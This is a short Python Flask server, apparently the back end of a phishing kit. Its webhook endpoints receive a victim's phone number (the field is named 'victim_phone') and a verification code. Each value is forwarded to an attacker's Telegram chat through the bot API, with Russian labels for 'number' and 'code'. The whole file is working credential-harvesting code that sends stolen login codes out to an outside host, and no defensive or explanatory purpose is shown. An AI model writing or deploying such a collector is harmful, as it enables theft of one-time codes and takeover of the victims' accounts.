from flask import Flask, request, jsonify
import os
import requests

app = Flask(__name__)

BOT_TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "")
CHAT_ID = os.environ.get("YOUR_CHAT_ID", "")

def send_tg(text):
    if not BOT_TOKEN or not CHAT_ID:
        return
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    requests.post(url, json={"chat_id": CHAT_ID, "text": text}, timeout=10)

@app.route('/', methods=['GET'])
def home():
    return "Server is running"

@app.route('/webhook/phone', methods=['GET', 'POST'])
def phone():
    p = request.args.get('phone') or (request.json or {}).get('victim_phone', '')
    if p:
        send_tg(f"📱 Номер: {p}")
    return jsonify({"status": "ok"})

@app.route('/webhook/code', methods=['GET', 'POST'])
def code():
    c = request.args.get('code') or (request.json or {}).get('code', '')
    if c:
        send_tg(f"🔑 Код: {c}")
    return jsonify({"status": "ok"})

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
